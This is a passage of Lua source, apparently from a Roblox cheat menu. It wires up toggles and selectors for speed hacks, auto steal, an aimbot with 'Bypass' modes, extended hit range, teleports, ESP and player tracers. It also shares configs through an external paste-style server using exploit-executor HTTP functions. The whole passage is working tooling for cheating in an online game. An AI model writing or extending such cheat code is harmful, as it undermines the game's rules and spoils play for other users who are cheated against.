for line in body:gmatch("[^\r\n]+") do local good, event = pcall(function() return HttpService:JSONDecode(line) end); if good and type(event)=="table" and event.event=="message" and type(event.message)=="string" then out[#out+1]=event.message end end
return out
end
local function vestPost(url, body)
local request=(type(syn)=="table" and syn.request) or (type(http)=="table" and http.request) or http_request or request
if type(request) ~= "function" then return false, "HTTP request is unavailable" end
local ok, response=pcall(request,{Url=url,Method="POST",Headers={["Content-Type"]="text/plain"},Body=body}); local status=type(response)=="table" and tonumber(response.StatusCode)
return ok and type(response)=="table" and (response.Success==true or (status and status>=200 and status<300)), "share server rejected the upload"
end
function Vest.BuildShareConfig()
local data={version=1,shareKind="full",speeds={},toggles={},keybinds={}}
data.aimbotChoice = _L.aimChoice
for _,key in ipairs({"NormalBoost","NormalSteal","LaggerBoost","LaggerSteal","HardHitRange"}) do data.speeds[key]=tonumber(speedValues[key]) end
for name,value in pairs(toggleStates or {}) do if type(value)=="boolean" then data.toggles[name]=value end end
for _,bind in ipairs(Vest.binds) do if bind.id and bind.key then data.keybinds[bind.id]=bind.key.Name end end
return data
end
function Vest.ShareConfig(callback)
task.spawn(function()
local good,json=pcall(function() return HttpService:JSONEncode(Vest.BuildShareConfig()) end); if not good then callback(false,"could not encode settings"); return end
local rng,chosen=Random.new(),nil
for _=1,8 do local n=rng:NextInteger(1000,9999); local existing=vestMessages(VEST_SHARE_PREFIX..n); if existing==nil then callback(false,"no connection to share server"); return end; if #existing==0 then chosen=n; break end end
if not chosen then callback(false,"could not find a free code"); return end
local total=math.ceil(#json/VEST_SHARE_CHUNK)
for i=1,total do local chunk=json:sub((i-1)*VEST_SHARE_CHUNK+1,i*VEST_SHARE_CHUNK); local posted,err=vestPost(VEST_SHARE_BASE..VEST_SHARE_PREFIX..chosen,string.format("VEST1|%d|%d|%s",i,total,chunk)); if not posted then callback(false,err); return end end
callback(true,string.format("vyse-%04d",chosen))
end)
end
function Vest.ImportConfig(input,callback)
task.spawn(function()
local digits=tostring(input or ""):lower():match("vyse%-?(%d%d%d%d)%s*$"); if not digits then callback(false,"enter a code like vyse-2929"); return end
local messages=vestMessages(VEST_SHARE_PREFIX..digits); if messages==nil then callback(false,"no connection to share server"); return end
local parts,total={},0; for _,message in ipairs(messages) do local i,n,chunk=message:match("^VEST1|(%d+)|(%d+)|(.*)$"); if i then parts[tonumber(i)]=chunk; total=math.max(total,tonumber(n)) end end
if total==0 then callback(false,"code not found or expired"); return end
local joined={}; for i=1,total do if not parts[i] then callback(false,"code is incomplete"); return end; joined[i]=parts[i] end
local good,data=pcall(function() return HttpService:JSONDecode(table.concat(joined)) end); if not good or type(data)~="table" then callback(false,"config is corrupted"); return end
if type(data.speeds)=="table" then for key,value in pairs(data.speeds) do if speedValues[key] and tonumber(value) then speedValues[key]=tonumber(value) end end end
	if Vest.syncHitRange then Vest.syncHitRange(_L.setHardHitRange(speedValues.HardHitRange)) end
	if type(data.aimbotChoice) == "string" then _L.changeAimMode(data.aimbotChoice) end
if type(data.toggles)=="table" then for name,value in pairs(data.toggles) do if type(value)=="boolean" and toggleStates[name]~=nil then feat(name,value) end end end
if type(data.keybinds)=="table" then for _,bind in ipairs(Vest.binds) do local name=data.keybinds[bind.id]; if type(name)=="string" then local valid,key=pcall(function() return Enum.KeyCode[name] end); if valid and key then bind.key=key; bind.refresh() end end end; Vest.saveBinds() end
pcall(saveConfig); callback(true)
end)
end
	local selectorScrim
	local function closeSelector()
		if selectorScrim then pcall(function() selectorScrim:Destroy() end); selectorScrim = nil end
	end
	local function openSelector(title, entries, onPick, asList)
		closeSelector()
		local scrim = create("TextButton", {
			Name = "VestSelector", Size = UDim2.fromScale(1, 1),
			BackgroundColor3 = Color3.new(0, 0, 0), BackgroundTransparency = 0.45,
			AutoButtonColor = false, Text = "", ZIndex = 200,
		}, vestScreenGui)
		selectorScrim = scrim
		scrim.MouseButton1Click:Connect(closeSelector)
		local panel = create("Frame", {
			AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromOffset(290, 360), BackgroundColor3 = Color3.fromRGB(16, 16, 22),
			BackgroundTransparency = 0.04, BorderSizePixel = 0, Active = true, ZIndex = 201,
		}, scrim)
		addCorner(panel, 16); addStroke(panel, THEME.accent, 1.5, 0.3)
		create("TextLabel", {
			Position = UDim2.fromOffset(16, 10), Size = UDim2.new(1, -64, 0, 26),
			BackgroundTransparency = 1, Text = string.upper(title), TextSize = 14,
			Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(255, 255, 255),
			TextXAlignment = Enum.TextXAlignment.Left, ZIndex = 202,
		}, panel)
		local closeButton = create("TextButton", {
			AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -10, 0, 10),
			Size = UDim2.fromOffset(28, 26), BackgroundColor3 = THEME.field,
			AutoButtonColor = false, Text = "X", TextSize = 12,
			Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(255, 255, 255), ZIndex = 202,
		}, panel)
		addCorner(closeButton, 8)
		closeButton.MouseButton1Click:Connect(closeSelector)
		local scroll = create("ScrollingFrame", {
			Position = UDim2.fromOffset(10, 46), Size = UDim2.new(1, -20, 1, -56),
			BackgroundTransparency = 1, BorderSizePixel = 0, ScrollBarThickness = 3,
			CanvasSize = UDim2.new(), AutomaticCanvasSize = Enum.AutomaticSize.Y, ZIndex = 202,
		}, panel)
		if asList then
			create("UIListLayout", { Padding = UDim.new(0, 6), SortOrder = Enum.SortOrder.LayoutOrder }, scroll)
		else
			create("UIGridLayout", {
				CellSize = UDim2.fromOffset(82, 104), CellPadding = UDim2.fromOffset(6, 6),
				SortOrder = Enum.SortOrder.LayoutOrder,
			}, scroll)
		end
		for index, entry in ipairs(entries) do
			local card = create("TextButton", {
				LayoutOrder = index, AutoButtonColor = false, Text = "",
				Size = asList and UDim2.new(1, -6, 0, 38) or UDim2.fromOffset(82, 104),
				BackgroundColor3 = THEME.row, BackgroundTransparency = 0.2, ZIndex = 203,
			}, scroll)
			addCorner(card, 10)
			addStroke(card, entry.current and THEME.accent or THEME.stroke,
				entry.current and 2 or 1, entry.current and 0 or 0.55)
			if asList then
				create("TextLabel", {
					Position = UDim2.fromOffset(12, 0), Size = UDim2.new(1, -40, 1, 0),
					BackgroundTransparency = 1, Text = entry.label, TextSize = 13,
					Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(255, 255, 255),
					TextXAlignment = Enum.TextXAlignment.Left, ZIndex = 204,
				}, card)
				if entry.current then
					create("TextLabel", {
						AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -10, 0.5, 0),
						Size = UDim2.fromOffset(18, 18), BackgroundTransparency = 1, Text = "✓",
						TextSize = 15, Font = Enum.Font.FredokaOne, TextColor3 = THEME.accent, ZIndex = 204,
					}, card)
				end
			else
				local preview = create("ImageLabel", {
					Position = UDim2.fromOffset(5, 5), Size = UDim2.fromOffset(72, 72),
					BackgroundColor3 = entry.color or Color3.fromRGB(10, 10, 14), BorderSizePixel = 0,
					Image = entry.image or "", ScaleType = Enum.ScaleType.Crop, ZIndex = 204,
				}, card)
				addCorner(preview, 8)
				create("TextLabel", {
					Position = UDim2.fromOffset(3, 80), Size = UDim2.new(1, -6, 0, 22),
					BackgroundTransparency = 1, Text = entry.label, TextSize = 10, TextWrapped = true,
					Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(255, 255, 255), ZIndex = 204,
				}, card)
			end
			card.MouseButton1Click:Connect(function()
				closeSelector()
				onPick(entry)
			end)
		end
	end
	local function addSelector(page, text, getLabel, open)
		local _, container = addRow(page, text)
		local button = create("TextButton", {
			Size = UDim2.fromOffset(118, 28), LayoutOrder = 2,
			BackgroundColor3 = THEME.field, AutoButtonColor = false, Text = getLabel(),
			TextSize = 11, Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(255, 255, 255),
			TextXAlignment = Enum.TextXAlignment.Left, TextTruncate = Enum.TextTruncate.AtEnd,
		}, container)
		addCorner(button, 8); addGloss(button, 8, 0.8)
		addStroke(button, THEME.stroke, 1, 0.4); addPress(button)
		create("UIPadding", { PaddingLeft = UDim.new(0, 9), PaddingRight = UDim.new(0, 22) }, button)
		create("TextLabel", {
			AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, 18, 0.5, 0),
			Size = UDim2.fromOffset(14, 14), BackgroundTransparency = 1, Text = ">",
			TextSize = 12, Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(255, 255, 255), Rotation = 90,
		}, button)
		button.MouseButton1Click:Connect(function() open(button) end)
		return button
	end
	-- Fall's visible Aimbot Mode selector.
	local aimbotSelectorButton
	_L.combatNotice = notify
	_L.showAimChoice = function(choice)
		Vest.aimbotChoice = choice
		if aimbotSelectorButton then aimbotSelectorButton.Text = choice end
	end
	_L.showAimChoice(_L.aimChoice)
	local function vestAimbotToggle(on)
		if ts("Aimbot") ~= (on == true) then feat("Aimbot", on == true) end
	end
	local function openAimbotSelector()
		local entries = {}
		for _, choice in ipairs({ "Normal", "Bypass", "Bypass V3" }) do
			table.insert(entries, {label = choice, value = choice, current = choice == _L.aimChoice})
		end
		openSelector("Aimbot Mode", entries, function(entry)
			_L.changeAimMode(entry.value)
		end, true)
	end
	-- End Fall mode selector.
	local function skinPreviewId(skin)
		local id = type(skin.accessories) == "table" and skin.accessories[1] or nil
		if not id then id = tostring(skin.hats or ""):match("%d+") end
		return id
	end
	local function avatarCurrentLabel()
		if not ts("Awoken Custom Skins") then return "None" end
		local key = tostring(_G._KawatanSkinColor or "1")
		local skin
		pcall(function()
			for _, item in ipairs(_G.__AwokenSkinCatalog and _G.__AwokenSkinCatalog() or {}) do
				if item.key == key then skin = item.skin; break end
			end
		end)
		return skin and tostring(skin.displayName or key) or ("Skin " .. key)
	end
	local avatarSelectorButton
	local function openAvatarSelector()
		local current = tostring(_G._KawatanSkinColor or "1")
		local enabled = ts("Awoken Custom Skins")
		local entries = { { label = "None", value = "__off", current = not enabled } }
		local ok, catalog = pcall(function() return _G.__AwokenSkinCatalog and _G.__AwokenSkinCatalog() or {} end)
		for _, item in ipairs(ok and catalog or {}) do
			local id = skinPreviewId(item.skin)
			table.insert(entries, {
				label = tostring(item.skin.displayName or item.key), value = item.key,
				image = id and ("rbxthumb://type=Asset&id=" .. tostring(id) .. "&w=150&h=150") or nil,
				current = enabled and item.key == current,
			})
		end
		openSelector("Fall Skins", entries, function(entry)
			local handle = Vest.toggles and Vest.toggles.vestSkins
			if entry.value == "__off" then
				if handle then handle.set(false) else feat("Awoken Custom Skins", false) end
			else
				if _G.__ExoticVioletteSkinSet then pcall(_G.__ExoticVioletteSkinSet, entry.value) end
				if handle then handle.set(true) else feat("Awoken Custom Skins", true) end
			end
			if avatarSelectorButton then avatarSelectorButton.Text = entry.label end
		end, false)
	end
	local BAT_SWATCH = {
		["Default"] = Color3.fromRGB(110, 110, 120), ["Abyss Blue"] = Color3.fromRGB(0, 40, 150),
		["Venom Green"] = Color3.fromRGB(20, 255, 50), ["Royal Gold"] = Color3.fromRGB(255, 200, 0),
		["Velvet Rose"] = Color3.fromRGB(220, 20, 100), ["Crimson Night"] = Color3.fromRGB(90, 0, 20),
		["RGB"] = Color3.fromRGB(180, 80, 255),
	}
	local function batSkinCurrent()
		if Vest.batSkinPick then return Vest.batSkinPick end
		local ok, value = pcall(function() return batSkinMode end)
		return (ok and type(value) == "string" and value ~= "") and value or "Default"
	end
	local batSelectorButton
	local function openBatSelector()
		local modes = _G.__ExoticBatSkinModes
		if type(modes) ~= "table" then
			modes = { "Default", "Abyss Blue", "Venom Green", "Royal Gold", "Velvet Rose", "Crimson Night", "RGB" }
		end
		local current = batSkinCurrent()
		local entries = {}
		for _, mode in ipairs(modes) do
			table.insert(entries, {
				label = mode, value = mode, color = BAT_SWATCH[mode] or Color3.fromRGB(110, 110, 120),
				current = mode == current,
			})
		end
		openSelector("Bat Skins", entries, function(entry)
			Vest.batSkinPick = entry.value
			if _G.__ExoticBatSkinSet then pcall(_G.__ExoticBatSkinSet, entry.value) end
			pcall(saveConfig)
			if batSelectorButton then batSelectorButton.Text = entry.label end
		end, false)
	end
		local movePage = createTab("Speed", 1)
		local function updateBuiltInSpeed(key, value, minimum, integerOnly)
			value = tonumber(value)
			if not value then return end
			value = math.max(minimum or 1, value)
			value = math.floor(value * 10 + 0.5) / 10
			speedValues[key] = value
			if key == "NormalBoost" then
				normalSpeed = value
				_G.__ExoticNormalSpeed = value
			elseif key == "NormalSteal" then
				carrySpeed = value
				_G.__ExoticCarrySpeed = value
			elseif key == "LaggerBoost" then
				laggerSpeed = value
				_G.__ExoticLaggerSpeed = value
			elseif key == "LaggerSteal" then
				speedValues.LaggerSteal = value
				_G.__ExoticLaggerCarrySpeed = value
			end
			pcall(function() if _G.__refreshSpeedBoost then _G.__refreshSpeedBoost() end end)
			pcall(function() if _G.__ExoticRefreshSpeed then _G.__ExoticRefreshSpeed() end end)
			pcall(saveConfig)
		end
		addSection(movePage, "SPEED")
		addInput(movePage, "Normal Speed", "normalSpeedValue", speedValues.NormalBoost or normalSpeed or 59.5, function(v)
			updateBuiltInSpeed("NormalBoost", v, 1, false)
		end)
		addInput(movePage, "Carry Speed", "carrySpeedValue", speedValues.NormalSteal or carrySpeed or 28.8, function(v)
			updateBuiltInSpeed("NormalSteal", v, 1, false)
		end)
		addSection(movePage, "LAGGER")
		addInput(movePage, "Lagger Speed", "laggerSpeedValue", speedValues.LaggerBoost or laggerSpeed or 24.5, function(v)
			updateBuiltInSpeed("LaggerBoost", v, 1, false)
		end)
		addInput(movePage, "Lagger Carry Speed", "laggerCarrySpeedValue", speedValues.LaggerSteal or 15, function(v)
			updateBuiltInSpeed("LaggerSteal", v, 1, false)
		end)
		addSection(movePage, "MODES")
		addToggle(movePage, "Carry Mode", "carrySpeed", ts("Carry Speed"), nil, function(s)
			feat("Carry Speed", s)
		end)
		addToggle(movePage, "Speed Boost", "speedBoost", ts("Speed Boost"), nil, function(s)
			feat("Speed Boost", s)
		end)
		addToggle(movePage, "Auto Carry", "autoCarry", ts("Auto Carry Speed"), nil, function(s)
			feat("Auto Carry Speed", s)
		end)
		addToggle(movePage, "Lagger Mode", "lagger", ts("Lagger"), nil, function(s)
			feat("Lagger", s)
		end)
		addToggle(movePage, "Inf Jump", "infJump", ts("Inf Jump"), nil, function(s) feat("Inf Jump", s) end)
		local infJumpModeSelector = addSelector(movePage, "Inf Jump Mode", function()
			return string.upper(tostring(_G.__ExoticInfJumpMode or "manual"))
		end, function(button)
			_G.__ExoticInfJumpMode = (string.lower(tostring(_G.__ExoticInfJumpMode or "manual")) == "hold") and "manual" or "hold"
			button.Text = string.upper(_G.__ExoticInfJumpMode)
			pcall(saveConfig)
			notify("Inf Jump mode: " .. string.upper(_G.__ExoticInfJumpMode))
		end)
		addToggle(movePage, "Anti Ragdoll", "antiRagdoll", ts("Anti Ragdoll"), nil, function(s) feat("Anti Ragdoll", s) end)
		addToggle(movePage, "Ragdoll TP", "ragdollTP", ts("Ragdoll TP"), nil, function(s) feat("Ragdoll TP", s) end)
		addToggle(movePage, "Unwalk", "unwalk", ts("Unwalk"), nil, function(s) feat("Unwalk", s) end)
		addToggle(movePage, "No Collision", "noCollision", ts("No Player Collision"), nil, function(s)
			feat("No Player Collision", s)
		end)
		addToggle(movePage, "Anti Void", "antiVoid", ts("Anti Void"), nil, function(s) feat("Anti Void", s) end)
		addToggle(movePage, "Auto TP Down", "autoTPDown", ts("Auto TP Down"), nil, function(s) feat("Auto TP Down", s) end)
		addToggle(movePage, "Autoplay", "autoplay", ts("Autoplay"), nil, function(s) feat("Autoplay", s) end)
	local combatPage = createTab("Combat", 2)
	addSection(combatPage, "Auto Grab")
	addToggle(combatPage, "Auto Steal", "autoSteal", ts("auto steal"), nil, function(s)
		feat("auto steal", s)
	end)
		addSelector(combatPage, "Auto Steal Mode", function()
			return (autoStealMode == "v2") and "V2" or "V1"
		end, function(button)
			local nextMode = (autoStealMode == "v2") and "v1" or "v2"
			autoStealMode = nextMode
			_G.__ExoticAutoStealMode = nextMode
			button.Text = (nextMode == "v2") and "V2" or "V1"
			pcall(saveConfig)
			notify("Auto Steal mode: " .. button.Text)
		end)
	addButton(combatPage, "Drop Brainrot", "DROP", function() if FeatureToggles["Drop"] then pcall(FeatureToggles["Drop"], "button") end end)
	addToggle(combatPage, "Ragdoll Steal", "ragdollSteal", ts("Ragdoll Steal"), nil, function(s)
		feat("Ragdoll Steal", s)
	end)
	addSection(combatPage, "Defense")
	addToggle(combatPage, "Anti Bat", "antiBat", ts("Anti Bat"), nil, function(s) feat("Anti Bat", s) end)
	addToggle(combatPage, "Anti Lagger", "antiLagger", ts("Anti Lagger"), nil, function(s) feat("Anti Lagger", s) end)
	addToggle(combatPage, "Ragdoll Counter", "ragCounter", ts("Ragdoll Counter"), nil, function(s)
		feat("Ragdoll Counter", s)
	end)
	addToggle(combatPage, "Medusa Counter", "medCounter", ts("Medusa Counter"), nil, function(s)
		feat("Medusa Counter", s)
	end)
	addToggle(combatPage, "Anti Fling", "antiFling", ts("Anti Fling"), nil, function(s) feat("Anti Fling", s) end)
	addToggle(combatPage, "Anti Die", "antiDie", ts("Anti Die"), nil, function(s) feat("Anti Die", s) end)
	addSection(combatPage, "Offense")
	aimbotSelectorButton = addSelector(combatPage, "Aimbot Mode", function() return Vest.aimbotChoice end, openAimbotSelector)
	addToggle(combatPage, "Aimbot", "aimbot", ts("Aimbot"), nil, function(s) vestAimbotToggle(s) end)
	addToggle(combatPage, "Hard Hit", "hardHit", ts("Hard Hit"), nil, function(s) feat("Hard Hit", s) end)
	Vest.syncHitRange = addSlider(combatPage, "Hard Hit Range", "hardHitRange", 1, 100, speedValues.HardHitRange, function(v)
		_L.setHardHitRange(v)
		saveConfig()
	end)
	addToggle(combatPage, "Perfect Hit", "perfectHit", ts("Perfect Hit"), nil, function(s) feat("Perfect Hit", s) end)
	addToggle(combatPage, "Body Lock", "bodyLock", ts("Body Lock"), nil, function(s) feat("Body Lock", s) end)
	addToggle(combatPage, "Mirror TP", "mirrorTP", ts("Mirror TP"), nil, function(s) feat("Mirror TP", s) end)
	addToggle(combatPage, "TP Bat", "tpBat", ts("TP Bat"), nil, function(s) feat("TP Bat", s) end)
	addToggle(combatPage, "Confuser", "confuser", ts("Confuser"), nil, function(s) feat("Confuser", s) end)
	addToggle(combatPage, "Medusa Delay", "medDelay", ts("Medusa Steal Delay"), nil, function(s)
		feat("Medusa Steal Delay", s)
	end)
	addSection(combatPage, "Auto After Drop")
	addToggle(combatPage, "Auto Aimbot On Drop", "autoAfterDrop", ts("Auto Hit After Drop"), nil, function(s)
		if toggleStates then toggleStates["Auto Hit After Drop"] = s == true end
		feat("Auto Hit After Drop", s)
	end)
	_G.__ExoticAutoAfterDropMode = "AIMBOT"
	local visualsPage = createTab("Visual", 3)
		addSection(visualsPage, "INTERFACE")

		-- Helper: Malware-style row with < value > arrows
		local function addCycleRow(page, label, getValue, cycleFn)
			local row = create("Frame", {
				Size = UDim2.new(1, 0, 0, 52),
				BackgroundColor3 = Color3.fromRGB(20, 20, 26),
				BackgroundTransparency = 0.12,
				BorderSizePixel = 0,
			}, page)
			addCorner(row, 14)
			local stroke = addStroke(row, Color3.fromRGB(55, 55, 70), 1, 0.3)

			create("TextLabel", {
				Position = UDim2.fromOffset(16, 0), Size = UDim2.new(0.38, 0, 1, 0),
				BackgroundTransparency = 1, Text = label, TextSize = 15,
				Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(235, 235, 245),
				TextXAlignment = Enum.TextXAlignment.Left,
			}, row)

			local leftBtn = create("TextButton", {
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.new(0.55, 0, 0.5, 0), Size = UDim2.fromOffset(30, 30),
				BackgroundColor3 = Color3.fromRGB(32, 32, 42), BorderSizePixel = 0,
				Text = "<", TextSize = 16, Font = Enum.Font.FredokaOne,
				TextColor3 = Color3.fromRGB(220, 220, 230), AutoButtonColor = false,
			}, row)
			addCorner(leftBtn, 10)
			addStroke(leftBtn, Color3.fromRGB(70, 70, 85), 1, 0.4)

			local valueLbl = create("TextLabel", {
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.new(0.72, 0, 0.5, 0), Size = UDim2.fromOffset(90, 30),
				BackgroundTransparency = 1, Text = getValue(), TextSize = 14,
				Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(245, 245, 250),
				TextXAlignment = Enum.TextXAlignment.Center,
			}, row)

			local rightBtn = create("TextButton", {
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.new(0.89, 0, 0.5, 0), Size = UDim2.fromOffset(30, 30),
				BackgroundColor3 = Color3.fromRGB(32, 32, 42), BorderSizePixel = 0,
				Text = ">", TextSize = 16, Font = Enum.Font.FredokaOne,
				TextColor3 = Color3.fromRGB(220, 220, 230), AutoButtonColor = false,
			}, row)
			addCorner(rightBtn, 10)
			addStroke(rightBtn, Color3.fromRGB(70, 70, 85), 1, 0.4)

			local function doCycle(dir)
				cycleFn(dir)
				valueLbl.Text = getValue()
			end
			leftBtn.MouseButton1Click:Connect(function() doCycle(-1) end)
			rightBtn.MouseButton1Click:Connect(function() doCycle(1) end)
			return valueLbl
		end

		-- Background
		addCycleRow(visualsPage, "Background", function()
			local themes = {"Red", "Purple", "Blue", "Green", "Black", "Pink"}
			local ct = tostring(_G["_ExoticHub_UI_ColorTheme"] or "red")
			for _, t in ipairs(themes) do if string.lower(t) == string.lower(ct) then return t end end
			return "Red"
		end, function(dir)
			local themes = {"Red", "Purple", "Blue", "Green", "Black", "Pink"}
			local ct = tostring(_G["_ExoticHub_UI_ColorTheme"] or "red")
			local idx = 1
			for i, t in ipairs(themes) do if string.lower(t) == string.lower(ct) then idx = i break end end
			idx = ((idx - 1 + dir) % #themes) + 1
			_G["_ExoticHub_UI_ColorTheme"] = string.lower(themes[idx])
			pcall(saveConfig)
			if type(_G.__ExoticApplyMenuBackgroundThemeTint) == "function" then pcall(_G.__ExoticApplyMenuBackgroundThemeTint) end
		end)

		-- Buttons
		addCycleRow(visualsPage, "Buttons", function()
			return _G.__VYSE_ButtonStyle or "V1"
		end, function(dir)
			local styles = {"V1", "V2", "V3", "Pill", "Flat"}
			local cur = _G.__VYSE_ButtonStyle or "V1"
			local idx = 1
			for i, s in ipairs(styles) do if s == cur then idx = i break end end
			idx = ((idx - 1 + dir) % #styles) + 1
			_G.__VYSE_ButtonStyle = styles[idx]
			pcall(saveConfig)
		end)

		-- Theme Color
		addCycleRow(visualsPage, "Theme Color", function()
			local themes = {"Red", "Purple", "Blue", "Green", "Black", "Pink", "Rainbow"}
			local ct = tostring(_G["_ExoticHub_UI_ColorTheme"] or "red")
			for _, t in ipairs(themes) do if string.lower(t) == string.lower(ct) then return t end end
			return "Red"
		end, function(dir)
			local themes = {"Red", "Purple", "Blue", "Green", "Black", "Pink", "Rainbow"}
			local ct = tostring(_G["_ExoticHub_UI_ColorTheme"] or "red")
			local idx = 1
			for i, t in ipairs(themes) do if string.lower(t) == string.lower(ct) then idx = i break end end
			idx = ((idx - 1 + dir) % #themes) + 1
			_G["_ExoticHub_UI_ColorTheme"] = string.lower(themes[idx])
			pcall(saveConfig)
			if type(_G.__ExoticApplyMenuBackgroundThemeTint) == "function" then pcall(_G.__ExoticApplyMenuBackgroundThemeTint) end
		end)

		-- Title Color
		addCycleRow(visualsPage, "Title Color", function()
			return _G.__VYSE_TitleColor or "Rainbow LED"
		end, function(dir)
			local opts = {"Rainbow LED", "White", "Red", "Purple", "Blue", "Gold"}
			local cur = _G.__VYSE_TitleColor or "Rainbow LED"
			local idx = 1
			for i, o in ipairs(opts) do if o == cur then idx = i break end end
			idx = ((idx - 1 + dir) % #opts) + 1
			_G.__VYSE_TitleColor = opts[idx]
			pcall(saveConfig)
		end)

		-- Toggles (bigger)
		addToggle(visualsPage, "Lock GUI", "lockGui", function() return _G.__VYSE_LockGUI == true end, nil, function(s)
			_G.__VYSE_LockGUI = s == true
			pcall(saveConfig)
		end)
		addToggle(visualsPage, "Hide Button", "hideButton", function() return _G.__VYSE_HideButton == true end, nil, function(s)
			_G.__VYSE_HideButton = s == true
			pcall(saveConfig)
		end)
		addToggle(visualsPage, "Background on Steal Bar", "awokenStealBarBg", function() return _G.__AwokenBackgroundOnStealBar == true end, nil, function(state)
			_G.__AwokenBackgroundOnStealBar = state == true
			if type(_G.__AwokenApplyStealBarBackground) == "function" then _G.__AwokenApplyStealBarBackground() end
			pcall(saveConfig)
		end)
		_G.__AwokenBackgroundOnStealBar = _G.__AwokenBackgroundOnStealBar == true
		task.defer(function()
			if type(_G.__AwokenRefreshButtonBackgrounds) == "function" then pcall(_G.__AwokenRefreshButtonBackgrounds) end
		end)
		local awokenButtonRefreshers = {}
		_G.__AwokenRegisterButtonRefresh = function(fn) table.insert(awokenButtonRefreshers, fn) end
		local function refreshAwokenButtonBackgrounds()
			for _, fn in ipairs(awokenButtonRefreshers) do pcall(fn) end
		end
		_G.__AwokenRefreshButtonBackgrounds = refreshAwokenButtonBackgrounds
		addSection(visualsPage, "Warnings & Overlays")
	addToggle(visualsPage, "High Ping Warning", "highPingWarn", function()
		return toggleStates and toggleStates["High Ping Warning"] ~= false
	end, nil, function(s)
		if toggleStates then toggleStates["High Ping Warning"] = s == true end
		if FeaturePostToggle and FeaturePostToggle["High Ping Warning"] then
			FeaturePostToggle["High Ping Warning"](s == true)
		end
		pcall(saveConfig)
	end)
	addToggle(visualsPage, "E01 Warning", "e01Warn", ts("E01 Warning"), nil, function(s)
		feat("E01 Warning", s)
	end)
	addToggle(visualsPage, "ESP Players", "espPlayers", ts("ESP Players"), nil, function(s)
		feat("ESP Players", s)
	end)
	addToggle(visualsPage, "Player Tracers", "playerTracers", ts("Player Tracers"), nil, function(s)
		feat("Player Tracers", s)
	end)
	addSection(visualsPage, "Graphics")
	addToggle(visualsPage, "Vivid Graphics", "vividGraphics", ts("Vivid Graphics"), nil, function(s) feat("Vivid Graphics", s) end)
	addToggle(visualsPage, "Saturated Colors", "saturated", ts("Saturated Colors"), nil, function(s) feat("Saturated Colors", s) end)
	addToggle(visualsPage, "Potato Graphics", "potato", ts("Potato Graphics"), nil, function(s) feat("Potato Graphics", s) end)
	addToggle(visualsPage, "FPS Boost", "fpsBoost", ts("FPS Boost"), nil, function(s) feat("FPS Boost", s) end)
	addToggle(visualsPage, "Anti Lag", "antiLag", ts("Anti Lag"), nil, function(s) feat("Anti Lag", s) end)
	addToggle(visualsPage, "Optimizer", "optimizer", ts("Optimizer"), nil, function(s) feat("Optimizer", s) end)
	addToggle(visualsPage, "Custom FOV", "customFOV", ts("Custom FOV"), nil, function(s) feat("Custom FOV", s) end)
	addToggle(visualsPage, "Stretch Res", "stretchRes", ts("Stretchz Res"), nil, function(s) feat("Stretchz Res", s) end)
	addToggle(visualsPage, "Sky Changer", "skyChanger", ts("Sky Changer"), nil, function(s) feat("Sky Changer", s) end)
	addSection(visualsPage, "Skins & Appearance")
	avatarSelectorButton = addSelector(visualsPage, "Fall Skins", avatarCurrentLabel, openAvatarSelector)
	batSelectorButton = addSelector(visualsPage, "Bat Skin", batSkinCurrent, openBatSelector)
	addToggle(visualsPage, "Fall Skins", "vestSkins", ts("Awoken Custom Skins"), nil, function(s) feat("Awoken Custom Skins", s) end)
	addToggle(visualsPage, "Fall Skin", "vestSkin", ts("Awoken Skin"), nil, function(s) feat("Awoken Skin", s) end)
	addToggle(visualsPage, "Headless Visual", "headless", ts("Headless Visual"), nil, function(s) feat("Headless Visual", s) end)
	addToggle(visualsPage, "Korblox Visual", "korblox", ts("Korblox Visual"), nil, function(s) feat("Korblox Visual", s) end)

	local backgroundPicker
	local function openPanelBackgroundPicker()
		if backgroundPicker then
			backgroundPicker.Visible = not backgroundPicker.Visible
			return
		end
		backgroundPicker = create("Frame", {
			Name = "PanelBackgroundPicker", AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5), Size = UDim2.fromOffset(280, 190),
			BackgroundColor3 = Color3.fromRGB(14, 14, 18), BackgroundTransparency = 0.02,
			BorderSizePixel = 0, ZIndex = 300, Active = true,
		}, vestScreenGui)
		addCorner(backgroundPicker, 16)
		addStroke(backgroundPicker, Color3.fromRGB(210, 210, 220), 1.2, 0.25)
		create("TextLabel", {Position = UDim2.fromOffset(14, 10), Size = UDim2.new(1, -28, 0, 22),
			BackgroundTransparency = 1, Text = "PANEL BACKGROUND", TextSize = 14, Font = Enum.Font.FredokaOne,
			TextColor3 = Color3.fromRGB(255, 255, 255), TextXAlignment = Enum.TextXAlignment.Left, ZIndex = 301,
		}, backgroundPicker)
		local list = create("Frame", {Position = UDim2.fromOffset(12, 42), Size = UDim2.new(1, -24, 1, -54), BackgroundTransparency = 1, ZIndex = 301}, backgroundPicker)
		create("UIListLayout", {Padding = UDim.new(0, 8), SortOrder = Enum.SortOrder.LayoutOrder}, list)
		for index, option in ipairs(panelBackgroundOptions) do
			local choice = create("ImageButton", {Size = UDim2.new(1, 0, 0, 58), BackgroundColor3 = Color3.fromRGB(28, 28, 34),
				BackgroundTransparency = 0.05, AutoButtonColor = false, Image = "", ImageTransparency = 0.12,
				ScaleType = Enum.ScaleType.Crop, ZIndex = 302, LayoutOrder = index,
			}, list)
			addCorner(choice, 12)
			addStroke(choice, Color3.fromRGB(255, 255, 255), 1, 0.45)
			local caption = create("TextLabel", {Size = UDim2.new(1, -18, 1, 0), Position = UDim2.fromOffset(9, 0),
				BackgroundTransparency = 1, Text = option.name, TextSize = 14, Font = Enum.Font.FredokaOne,
